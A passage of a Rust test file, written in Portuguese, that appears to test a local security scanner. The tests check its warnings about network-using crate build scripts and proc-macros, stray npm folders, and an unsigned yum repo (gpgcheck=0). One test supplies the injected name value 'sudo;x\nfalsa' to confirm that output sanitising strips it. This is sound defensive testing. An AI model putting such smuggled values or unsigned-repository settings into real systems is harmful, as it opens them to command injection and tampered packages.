    let r = projetos::analisar(&base, &Opcoes::default());
    assert_eq!(nivel(&r.avisos, "git-cache-versionado"), Some(Nivel::Baixo));
    assert_eq!(nivel(&r.avisos, "git-minificado"), Some(Nivel::Baixo));
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn build_rs_e_procmacro_do_registro() {
    let base = pasta("registro");
    let reg = base.join("registro");
    escrever(&reg.join("index.x/skia-bindings-0.1.0/build.rs"), "fn main(){ let _ = \"https://github.com/rust-skia/skia-binaries/releases\"; }\n");
    escrever(&reg.join("index.x/macro-estranha-0.1.0/Cargo.toml"), "[lib]\nproc-macro = true\n");
    escrever(&reg.join("index.x/macro-estranha-0.1.0/src/lib.rs"), "fn x(){ std::process::Command::new(\"true\"); }\n");
    let proj = base.join("proj");
    demo::repo(&proj);
    escrever(&proj.join("Cargo.lock"), "[[package]]\nname = \"skia-bindings\"\nversion = \"0.1.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n\n[[package]]\nname = \"macro-estranha\"\nversion = \"0.1.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n");
    let r = projetos::analisar(&proj, &Opcoes { registro_cargo: Some(reg), ..Default::default() });
    assert_eq!(nivel(&r.avisos, "cargo-build-rede-conhecido"), Some(Nivel::Info), "{:#?}", r.avisos);
    assert_eq!(nivel(&r.avisos, "cargo-build-rede"), None);
    assert_eq!(nivel(&r.avisos, "cargo-procmacro-rede"), Some(Nivel::Medio));
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn pastas_soltas_e_npm_no_lugar_errado() {
    let base = pasta("soltas");
    escrever(&base.join("baixado/package.json"), "{}");
    escrever(&base.join("errado/node_modules/x/package.json"), r#"{"name":"x"}"#);
    let mut cache = Cache::default();
    let r = varredura::varrer(&[base.clone()], &mut cache, &Opcoes::default());
    let achar = |n: &str| r.repos.iter().find(|x| x.caminho.ends_with(n)).map(|x| x.avisos.clone()).unwrap_or_default();
    assert_eq!(nivel(&achar("baixado"), "pasta-sem-git"), Some(Nivel::Baixo));
    assert_eq!(nivel(&achar("errado"), "npm-solto"), Some(Nivel::Medio));
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn nome_com_ponto_e_virgula_nao_cria_linha_falsa() {
    use muralha::compartilhado::texto::item;
    assert!(!item("sudo;x\nfalsa").contains(';'));
    assert!(!item("sudo;x\nfalsa").contains('\n'));
}

#[test]
fn repositorio_sem_assinatura_e_alto() {
    let base = pasta("repo-gpg");
    let raizes = demo::sistema(&base);
    let foto = autoexec::fotografar(&raizes);
    escrever(&raizes.sistema.join("etc/yum.repos.d/estranho.repo"), "[x]\nbaseurl=http://exemplo.invalid/\ngpgcheck=0\n");
    let d = autoexec::diferencas(&foto, &autoexec::fotografar(&raizes));
    let r = d.iter().find(|x| x.item.nome == "estranho.repo").unwrap();
    assert_eq!(r.aviso.nivel, Nivel::Alto);
    assert!(r.aviso.porque.contains("gpgcheck=0"));
    let _ = std::fs::remove_dir_all(&base);
}
